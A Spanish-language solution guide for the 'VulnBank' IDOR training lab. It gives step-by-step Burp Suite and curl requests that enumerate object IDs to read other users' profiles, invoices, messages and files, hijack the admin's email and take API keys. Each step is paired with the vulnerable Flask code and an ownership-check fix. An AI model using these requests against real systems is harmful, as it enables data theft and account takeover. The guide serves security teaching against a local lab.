# Solucionario — VulnBank IDOR Lab
## OWASP A01:2025 · Broken Access Control · Insecure Direct Object Reference

> **Advertencia:** Este documento es exclusivamente para uso educativo en el laboratorio VulnBank.
> No aplicar estas técnicas en sistemas sin autorización explícita.

---

## Tabla de contenidos

1. [Configuración del entorno](#0-configuración-del-entorno)
2. [Ejercicio 1 — Perfil de usuario](#ejercicio-1--perfil-de-usuario-idor-lectura-básica)
3. [Ejercicio 2 — Facturas con IDs secuenciales](#ejercicio-2--facturas-con-ids-secuenciales)
4. [Ejercicio 3 — Mensajes privados](#ejercicio-3--mensajes-privados)
5. [Ejercicio 4 — Documentos confidenciales](#ejercicio-4--documentos-confidenciales)
6. [Ejercicio 5 — Write IDOR y robo de API Key](#ejercicio-5--write-idor-y-robo-de-api-key)
7. [Resumen de vulnerabilidades y correcciones](#resumen-de-vulnerabilidades-y-correcciones)

---

## 0. Configuración del entorno

### Levantar el lab

```bash
cd idor-lab
./start.sh
```

El lab queda disponible en `http://localhost:5000`.

### Configurar Burp Suite como proxy

1. Abrir Burp Suite → pestaña **Proxy** → **Options**
2. Verificar que haya un listener en `127.0.0.1:8080`
3. En el navegador, configurar el proxy HTTP hacia `127.0.0.1:8080`
   - Firefox: Ajustes → Red → Configuración manual del proxy
   - Chrome: usar extensión FoxyProxy o proxy del sistema
4. Instalar el certificado CA de Burp Suite en el navegador:
   - Navegar a `http://burpsuite` con el proxy activo
   - Descargar e instalar el certificado

### Usuarios del laboratorio

| ID | Usuario   | Contraseña    | Rol   |
|----|-----------|---------------|-------|
| 1  | admin     | Admin@2025!   | admin |
| 2  | alice     | alice123      | user  |
| 3  | bob       | bob123        | user  |
| 4  | charlie   | charlie123    | user  |
| 5  | diana     | diana123      | user  |

### Cómo funciona la autenticación

Al iniciar sesión, el servidor devuelve un **token JWT** que debe incluirse en todas las peticiones:

```
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

> **Concepto clave:** El token identifica QUIÉN eres, pero la vulnerabilidad IDOR ocurre porque
> el servidor no verifica si tienes PERMISO para acceder al recurso que solicitas.

---

## Ejercicio 1 — Perfil de usuario (IDOR lectura básica)

### Objetivo

Estando autenticado como **alice** (ID=2), acceder al perfil privado del **admin** (ID=1) y obtener su SSN y saldo bancario.

### Concepto de la vulnerabilidad

El endpoint `GET /api/users/{id}/profile` acepta cualquier `id` en la URL y devuelve los datos sin verificar que el token pertenezca a ese usuario.

```
Correcto:   GET /api/users/2/profile   ← alice accede a su propio perfil ✅
Vulnerable: GET /api/users/1/profile   ← alice accede al perfil del admin ❌
```

---

### Solución paso a paso

#### Paso 1 — Iniciar sesión como alice

1. Navegar a `http://localhost:5000`
2. Ingresar credenciales: `alice` / `alice123`
3. Hacer clic en **Iniciar sesión**

#### Paso 2 — Ir al Ejercicio 1 y activar Burp Suite

1. En el dashboard, hacer clic en **Ejercicio 1**
2. En Burp Suite: **Proxy → Intercept → Intercept is ON**

#### Paso 3 — Capturar la petición legítima

1. En el campo "User ID objetivo", dejar el valor `2` (tu propio ID)
2. Hacer clic en **"Solicitar perfil"**
3. Burp Suite intercepta la petición:

```http
GET /api/users/2/profile HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

#### Paso 4 — Modificar el ID en Burp Suite

**Opción A — Modificar directamente en el Interceptor:**

1. En la petición capturada, cambiar `/api/users/2/profile` por `/api/users/1/profile`
2. Hacer clic en **Forward**

**Opción B — Usar Repeater (recomendado para práctica):**

1. Click derecho en la petición → **"Send to Repeater"**
2. Ir a la pestaña **Repeater**
3. Cambiar el número en la URL:
   ```
   GET /api/users/1/profile HTTP/1.1
   ```
4. Hacer clic en **Send**

#### Paso 5 — Analizar la respuesta

```json
HTTP/1.1 200 OK

{
    "address": "100 Admin Way, NY 10001",
    "balance": 999999.99,
    "email": "admin@vulnbank.local",
    "full_name": "Administrator",
    "id": 1,
    "phone": "+1-555-0100",
    "role": "admin",
    "ssn": "000-00-0001",
    "username": "admin"
}
```

### Flag del ejercicio

> `SSN del admin: 000-00-0001` | `Saldo: $999,999.99` | `role: admin`

### Bonus — Enumerar todos los perfiles

Probar con IDs del 1 al 5 en Repeater para obtener los datos de todos los usuarios.

| ID | Usuario | SSN          | Saldo      |
|----|---------|--------------|------------|
| 1  | admin   | 000-00-0001  | $999,999.99|
| 2  | alice   | 123-45-6789  | $12,500.00 |
| 3  | bob     | 987-65-4321  | $5,400.50  |
| 4  | charlie | 456-78-9012  | $8,750.25  |
| 5  | diana   | 789-01-2345  | $23,100.00 |

### Por qué es vulnerable

```python
# Código vulnerable en app.py — líneas del endpoint get_profile()
@app.route('/api/users/<int:user_id>/profile', methods=['GET'])
@require_auth
def get_profile(user_id):
    # ❌ Solo verifica que el token sea válido, NO que user_id == token.user_id
    user = conn.execute('SELECT * FROM users WHERE id=?', (user_id,)).fetchone()
    return jsonify(dict(user))
```

### Corrección

```python
@app.route('/api/users/<int:user_id>/profile', methods=['GET'])
@require_auth
def get_profile(user_id):
    # ✅ Verificar que el usuario solo acceda a su propio perfil
    if user_id != request.uid and request.role != 'admin':
        return jsonify({'error': 'Acceso denegado'}), 403
    ...
```

---

## Ejercicio 2 — Facturas con IDs secuenciales

### Objetivo

Estando autenticado como **bob** (cuyas facturas son IDs 4 y 5), acceder a las facturas de otros usuarios enumerando los IDs del 1 al 10. Obtener la factura confidencial del admin (ID=10).

### Concepto de la vulnerabilidad

Los IDs de facturas son **números secuenciales predecibles**. El endpoint no verifica que `invoice.user_id` coincida con el usuario del token.

```
Bob tiene facturas:   IDs 4, 5 ✅
Bob puede acceder a: IDs 1–10 ❌ (incluyendo facturas de alice, charlie, diana y admin)
```

---

### Solución paso a paso

#### Paso 1 — Observar las facturas propias (reconocimiento)

1. Iniciar sesión como `bob` / `bob123`
2. Navegar a **Ejercicio 2**
3. La tabla muestra las facturas de bob: IDs 4 y 5

#### Paso 2 — Capturar la petición en Burp Suite

1. Hacer clic en cualquier factura de la lista
2. Burp captura:

```http
GET /api/invoices/4 HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

#### Paso 3 — Enumeración manual con Repeater

1. Click derecho → **"Send to Repeater"**
2. Cambiar el ID de `4` a `1`, luego `2`, `3`... hasta `10`
3. Con ID=10:

```http
GET /api/invoices/10 HTTP/1.1
```

Respuesta:

```json
HTTP/1.1 200 OK

{
    "amount": 50000.0,
    "card_last4": "0000",
    "date": "2025-03-15",
    "description": "[CONFIDENCIAL] Pago auditoría de seguridad",
    "id": 10,
    "status": "paid",
    "user_id": 1
}
```

#### Paso 4 — Enumeración automática con Burp Intruder

1. Click derecho en la petición → **"Send to Intruder"**
2. Pestaña **Positions**: limpiar posiciones automáticas con **"Clear §"**
3. Seleccionar el número `4` en la URL y hacer clic en **"Add §"**:
   ```
   GET /api/invoices/§4§ HTTP/1.1
   ```
4. Pestaña **Payloads**:
   - Payload type: `Numbers`
   - From: `1` / To: `10` / Step: `1`
5. Clic en **"Start attack"**
6. Ordenar por **Length** descendente — las respuestas más largas tienen datos reales

**Resultado del ataque:**

| ID | user_id | Descripción                                | Monto      |
|----|---------|--------------------------------------------|------------|
| 1  | 2       | Suscripción Premium — Enero 2025           | $1,500.00  |
| 2  | 2       | Comisión transferencia internacional       | $250.00    |
| 3  | 2       | Depósito fondo de inversión                | $3,200.00  |
| 4  | 3       | Pago cuota préstamo personal Q1 *(propia)* | $750.00    |
| 5  | 3       | Mantenimiento de cuenta anual *(propia)*   | $120.00    |
| 6  | 4       | Depósito garantía inmueble — PENDIENTE     | $4,500.00  |
| 7  | 4       | Prima seguro de vida                       | $890.00    |
| 8  | 5       | Transferencia portafolio offshore          | $12,000.00 |
| 9  | 5       | Honorarios consultoría recibidos           | $500.00    |
| **10** | **1** | **[CONFIDENCIAL] Pago auditoría de seguridad** | **$50,000.00** |

### Flag del ejercicio

> `Factura ID=10` | `Descripción: [CONFIDENCIAL] Pago auditoría de seguridad` | `Monto: $50,000` | `card_last4: 0000`

### Por qué es vulnerable

```python
# ❌ No verifica inv['user_id'] == request.uid
@app.route('/api/invoices/<int:invoice_id>', methods=['GET'])
@require_auth
def get_invoice(invoice_id):
    inv = conn.execute('SELECT * FROM invoices WHERE id=?', (invoice_id,)).fetchone()
    return jsonify(dict(inv))
```

### Corrección

```python
# ✅ Verificar propiedad del recurso
def get_invoice(invoice_id):
    inv = conn.execute('SELECT * FROM invoices WHERE id=?', (invoice_id,)).fetchone()
    if inv['user_id'] != request.uid and request.role != 'admin':
        return jsonify({'error': 'Acceso denegado'}), 403
    return jsonify(dict(inv))
```

---

## Ejercicio 3 — Mensajes privados

### Objetivo

Estando autenticado como **bob** (que no tiene mensajes de admin), leer el mensaje privado que el admin envió a Alice (ID=1). Extraer la contraseña temporal que contiene.

### Concepto de la vulnerabilidad

El endpoint `GET /api/messages/{id}` devuelve el contenido completo de cualquier mensaje sin verificar que el usuario autenticado sea el remitente (`sender_id`) o el destinatario (`recipient_id`).

---

### Solución paso a paso

#### Paso 1 — Reconocimiento del inbox

1. Iniciar sesión como `bob` / `bob123`
2. Navegar a **Ejercicio 3**
3. El inbox de bob muestra el mensaje ID=2 (enviado por Alice a Bob)

> **Observación:** El inbox de bob solo muestra mensajes donde él es destinatario, pero el endpoint individual no tiene esa restricción.

#### Paso 2 — Capturar una petición de mensaje

1. Hacer clic en cualquier mensaje del inbox
2. Burp captura:

```http
GET /api/messages/2 HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

#### Paso 3 — Modificar el ID en Repeater

1. **"Send to Repeater"**
2. Cambiar el ID a `1`:

```http
GET /api/messages/1 HTTP/1.1
```

Respuesta:

```json
HTTP/1.1 200 OK

{
    "content": "Estimada Alice,\n\nHemos detectado actividad inusual. Tu contraseña temporal es: TempPass@2025!\nPor favor cámbiala inmediatamente. Código de verificación: 847291.\n\nAdmin VulnBank",
    "date": "2025-03-01",
    "id": 1,
    "is_read": 0,
    "recipient_id": 2,
    "sender_id": 1,
    "subject": "Alerta de seguridad en tu cuenta"
}
```

#### Paso 4 — Leer todos los mensajes (IDs 1–5)

| ID | sender_id | recipient_id | Contenido sensible |
|----|-----------|--------------|--------------------|
| 1  | 1 (admin) | 2 (alice)   | Contraseña temporal: `TempPass@2025!` · Código: `847291` |
| 2  | 2 (alice) | 3 (bob)     | SSN de Alice: `123-45-6789` · Número de pasaporte |
| 3  | 1 (admin) | 4 (charlie) | PIN premium: `8847` · Cuenta offshore: `CH-98765-43210` |
| 4  | 5 (diana) | 1 (admin)   | Código autorización: `AUTH-DIANA-7X9P2` · Contraseña: `BackupP@ss99!` |
| 5  | 3 (bob)   | 5 (diana)   | Token insider portal: `INS-TOKEN-BOB-2025-XR7` |

### Flag del ejercicio

> **Mensaje ID=1** | Contraseña temporal de Alice: `TempPass@2025!` | Código: `847291`
>
> **Mensaje ID=3** | PIN de Charlie: `8847`

### Por qué es vulnerable

```python
# ❌ No verifica sender_id ni recipient_id contra el token
@app.route('/api/messages/<int:msg_id>', methods=['GET'])
@require_auth
def get_message(msg_id):
    msg = conn.execute('SELECT * FROM messages WHERE id=?', (msg_id,)).fetchone()
    return jsonify(dict(msg))
```

### Corrección

```python
# ✅ Solo el remitente o destinatario pueden leer el mensaje
def get_message(msg_id):
    msg = conn.execute('SELECT * FROM messages WHERE id=?', (msg_id,)).fetchone()
    if msg['sender_id'] != request.uid and msg['recipient_id'] != request.uid:
        return jsonify({'error': 'Acceso denegado'}), 403
    return jsonify(dict(msg))
```

---

## Ejercicio 4 — Documentos confidenciales

### Objetivo

Estando autenticado como **bob**, acceder al archivo **ID=6** (backup de credenciales del admin) y al archivo **ID=5** (cuentas offshore de Diana).

### Concepto de la vulnerabilidad

El endpoint `GET /api/files/{id}` devuelve el **contenido completo** del archivo sin verificar que `file.owner_id` coincida con el usuario del token. Esto permite exfiltrar documentos financieros y credenciales de otros usuarios.

---

### Solución paso a paso

#### Paso 1 — Reconocimiento de archivos propios

1. Iniciar sesión como `bob` / `bob123`
2. Navegar a **Ejercicio 4**
3. El listado muestra solo el archivo de bob: `contrato_prestamo.pdf` (ID=3)

#### Paso 2 — Capturar la petición en Burp Suite

1. Hacer clic en el archivo propio para generar la petición
2. Burp captura:

```http
GET /api/files/3 HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

#### Paso 3 — Enumerar todos los archivos con Intruder

1. **"Send to Intruder"**
2. Marcar el `3` como posición: `GET /api/files/§3§`
3. Payload: Numbers del `1` al `6`
4. Resultado del ataque:

| ID | owner_id | filename                        |
|----|----------|---------------------------------|
| 1  | 2 (alice)   | declaracion_renta_2024.pdf   |
| 2  | 2 (alice)   | estado_cuenta_feb.pdf        |
| 3  | 3 (bob)     | contrato_prestamo.pdf *(propio)* |
| 4  | 4 (charlie) | portafolio_inversiones.xlsx  |
| 5  | 5 (diana)   | cuentas_offshore.pdf         |
| **6** | **1 (admin)** | **backup_credenciales.txt** |

#### Paso 4 — Acceder al archivo del admin (ID=6)

En Repeater, cambiar el ID a `6`:

```http
GET /api/files/6 HTTP/1.1
```

Respuesta:

```json
HTTP/1.1 200 OK

{
    "content": "RESPALDO ADMIN — ACCESO RESTRINGIDO\nalice:alice123\nbob:bob123\ncharlie:charlie123\ndiana:diana123\nadmin:Admin@2025!\nDB_PASSWORD=vulnbank_db_pass_2025\nJWT_SECRET=super-secret-lab-key-insecure-on-purpose",
    "description": "[ADMIN] Respaldo de credenciales sistema",
    "file_type": "txt",
    "filename": "backup_credenciales.txt",
    "id": 6,
    "owner_id": 1,
    "size": 890,
    "upload_date": "2025-01-01"
}
```

#### Paso 5 — Acceder al archivo de Diana (ID=5)

```http
GET /api/files/5 HTTP/1.1
```

Respuesta:

```json
{
    "content": "ESTRICTAMENTE CONFIDENCIAL — NO DISTRIBUIR\nTitular: Diana Prince\nCuenta Offshore: CH-9876543 (UBS Geneva, Suiza)\nSaldo: $1,250,000 USD\nContraseña banca online: Pr!nc3ss2025!\nCódigo SWIFT: UBSWCHZH80A",
    "filename": "cuentas_offshore.pdf",
    "owner_id": 5
}
```

### Flag del ejercicio

> **Archivo ID=6** | Credenciales del sistema:
> - `admin:Admin@2025!`
> - `DB_PASSWORD=vulnbank_db_pass_2025`
> - `JWT_SECRET=super-secret-lab-key-insecure-on-purpose`
>
> **Archivo ID=5** | Cuenta offshore de Diana: `CH-9876543` · Contraseña: `Pr!nc3ss2025!`

### Impacto en el mundo real

Con el `JWT_SECRET` obtenido del archivo ID=6, un atacante podría **forjar tokens JWT** para cualquier usuario, incluyendo el admin, sin necesidad de contraseña.

### Por qué es vulnerable

```python
# ❌ No verifica file['owner_id'] == request.uid
@app.route('/api/files/<int:file_id>', methods=['GET'])
@require_auth
def get_file(file_id):
    f = conn.execute('SELECT * FROM files WHERE id=?', (file_id,)).fetchone()
    return jsonify(dict(f))
```

### Corrección

```python
# ✅ Verificar propiedad del archivo
def get_file(file_id):
    f = conn.execute('SELECT * FROM files WHERE id=?', (file_id,)).fetchone()
    if f['owner_id'] != request.uid and request.role != 'admin':
        return jsonify({'error': 'Acceso denegado'}), 403
    return jsonify(dict(f))
```

---

## Ejercicio 5 — Write IDOR y robo de API Key

Este ejercicio expone **dos vulnerabilidades combinadas**. Es el más crítico porque permite una toma de control total de cuentas ajenas.

### Objetivos

- **5A (Write IDOR):** Autenticado como **bob** (ID=3), cambiar el email del admin (ID=1)
- **5B (Robo de credenciales):** Extraer la API Key del admin

---

## Ejercicio 5A — Write IDOR (Account Takeover)

### Concepto de la vulnerabilidad

El endpoint `PUT /api/account/{user_id}/email` acepta cualquier `user_id` en la URL sin verificar que corresponda al usuario autenticado. Esto permite modificar datos de cuentas ajenas → **account takeover**.

### Cadena de ataque en el mundo real

```
1. Atacante cambia el email del admin al suyo (Write IDOR)
          ↓
2. Solicita "olvidé mi contraseña" con ese email
          ↓
3. Recibe el enlace de reset en su propio correo
          ↓
4. Establece una nueva contraseña para la cuenta del admin
          ↓
5. Acceso total como administrador
```

### Solución paso a paso

#### Paso 1 — Verificar el email actual del admin

1. Iniciar sesión como `bob` / `bob123`, ir a **Ejercicio 5**
2. Con user_id=1, hacer clic en "Verificar configuración actual"
3. Capturar en Burp:

```http
GET /api/account/1/settings HTTP/1.1
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

Respuesta (email original del admin):

```json
{
    "email": "admin@vulnbank.local",
    "id": 1,
    "username": "admin"
}
```

#### Paso 2 — Capturar la petición PUT de actualización de email

1. En el formulario de la página, ingresar tu propio user_id (3) y un email cualquiera
2. Hacer clic en **"Cambiar email"**
3. Burp captura:

```http
PUT /api/account/3/email HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
Content-Type: application/json

{"email": "nuevo@ejemplo.com"}
```

#### Paso 3 — Modificar el user_id en Repeater

1. **"Send to Repeater"**
2. Cambiar `/api/account/3/email` → `/api/account/1/email`
3. Cambiar el body:

```http
PUT /api/account/1/email HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
Content-Type: application/json

{"email": "attacker@pwned.com"}
```

4. Clic en **Send**

Respuesta:

```json
HTTP/1.1 200 OK

{
    "message": "Email actualizado exitosamente para admin",
    "new_email": "attacker@pwned.com",
    "user_id": 1
}
```

#### Paso 4 — Verificar el cambio

```http
GET /api/account/1/settings HTTP/1.1
```

```json
{
    "email": "attacker@pwned.com",
    "id": 1,
    "username": "admin"
}
```

### Flag del ejercicio 5A

> El email del admin fue cambiado de `admin@vulnbank.local` a `attacker@pwned.com`
> siendo bob (un usuario sin privilegios).

---

## Ejercicio 5B — Robo de API Key

### Concepto de la vulnerabilidad

El endpoint `GET /api/account/{user_id}/apikey` devuelve la API key de cualquier usuario sin verificar autorización. En aplicaciones reales, las API keys son equivalentes a contraseñas.

### Solución paso a paso

#### Paso 1 — Capturar la petición de API Key propia

1. En la sección "B) Robo de API Key", ingresar tu propio ID (3) y hacer clic en "Obtener API Key"
2. Burp captura:

```http
GET /api/account/3/apikey HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

#### Paso 2 — Obtener la API Key del admin

En Repeater, cambiar el ID a `1`:

```http
GET /api/account/1/apikey HTTP/1.1
```

Respuesta:

```json
HTTP/1.1 200 OK

{
    "api_key": "sk-adm-2c30524cbc9672263664d34d",
    "user_id": 1,
    "username": "admin"
}
```

#### Paso 3 — Enumerar todas las API Keys con Intruder

1. **"Send to Intruder"** con la petición `GET /api/account/§1§/apikey`
2. Payload: Numbers del `1` al `5`

**Resultado:**

| user_id | username | api_key               |
|---------|----------|-----------------------|
| 1       | admin    | sk-adm-...           |
| 2       | alice    | sk-ali-...           |
| 3       | bob      | sk-bob-... *(propio)* |
| 4       | charlie  | sk-cha-...           |
| 5       | diana    | sk-dia-...           |

### Flag del ejercicio 5B

> API Key del admin: `sk-adm-XXXXXXXXXXXXXXXXXXXXXXXX` (prefijo `sk-adm-`)

### Por qué es vulnerable

```python
# ❌ Dos endpoints sin verificación de propiedad
@app.route('/api/account/<int:user_id>/email', methods=['PUT'])
@require_auth
def update_email(user_id):
    # Sin: if user_id != request.uid: return 403
    conn.execute('UPDATE users SET email=? WHERE id=?', (new_email, user_id))

@app.route('/api/account/<int:user_id>/apikey', methods=['GET'])
@require_auth
def get_apikey(user_id):
    # Sin: if user_id != request.uid: return 403
    return jsonify({'api_key': user['api_key']})
```

### Corrección

```python
# ✅ Verificar propiedad en AMBOS endpoints
def update_email(user_id):
    if user_id != request.uid and request.role != 'admin':
        return jsonify({'error': 'Acceso denegado'}), 403
    ...

def get_apikey(user_id):
    if user_id != request.uid and request.role != 'admin':
        return jsonify({'error': 'Acceso denegado'}), 403
    ...
```

---

## Resumen de vulnerabilidades y correcciones

| # | Endpoint                          | Tipo         | Impacto                     | Fix                                    |
|---|-----------------------------------|--------------|-----------------------------|----------------------------------------|
| 1 | `GET /api/users/{id}/profile`     | Read IDOR    | Exposición de PII, SSN, saldo | Verificar `user_id == token.uid`      |
| 2 | `GET /api/invoices/{id}`          | Read IDOR    | Acceso a datos financieros  | Verificar `invoice.user_id == token.uid`|
| 3 | `GET /api/messages/{id}`          | Read IDOR    | Lectura de mensajes privados| Verificar sender o recipient == token.uid|
| 4 | `GET /api/files/{id}`             | Read IDOR    | Exfiltración de documentos  | Verificar `file.owner_id == token.uid`|
| 5 | `PUT /api/account/{id}/email`     | **Write IDOR** | Account takeover completo | Verificar `user_id == token.uid`      |
| 5 | `GET /api/account/{id}/apikey`    | Read IDOR    | Robo de credenciales de API | Verificar `user_id == token.uid`      |

### Patrón de corrección universal

Todas las vulnerabilidades se corrigen con la misma verificación antes de acceder al recurso:

```python
# En Python/Flask:
if resource_owner_id != request.uid and request.role != 'admin':
    return jsonify({'error': 'Acceso denegado'}), 403
```

```javascript
// En Node.js/Express:
if (resource.userId !== req.user.id && req.user.role !== 'admin') {
    return res.status(403).json({ error: 'Acceso denegado' });
}
```

### Principio de diseño seguro

> **Siempre aplicar autorización basada en el objeto, no solo en el usuario.**
>
> No basta con verificar que el token sea válido (autenticación).
> Hay que verificar que el usuario tenga permiso sobre el **recurso específico** que solicita (autorización).

---

## Comandos rápidos de referencia

### Curl para pruebas desde terminal

```bash
# Login y obtener token
TOKEN=$(curl -s -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"bob","password":"bob123"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

# EJ1 — Perfil de otro usuario
curl -s http://localhost:5000/api/users/1/profile \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# EJ2 — Factura ajena
curl -s http://localhost:5000/api/invoices/10 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# EJ3 — Mensaje privado ajeno
curl -s http://localhost:5000/api/messages/1 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# EJ4 — Archivo ajeno
curl -s http://localhost:5000/api/files/6 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# EJ5A — Write IDOR (cambiar email del admin)
curl -s -X PUT http://localhost:5000/api/account/1/email \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@pwned.com"}' | python3 -m json.tool

# EJ5B — Robar API Key del admin
curl -s http://localhost:5000/api/account/1/apikey \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

### Gestión del lab con Docker

```bash
./start.sh                        # Iniciar el lab
docker compose logs -f            # Ver logs en tiempo real
docker compose stop               # Detener sin borrar datos
docker compose down -v            # Detener y resetear la base de datos
docker compose restart            # Reiniciar el contenedor
```

---

*Lab desarrollado para la clase de Burp Suite · OWASP A01:2025 Broken Access Control*
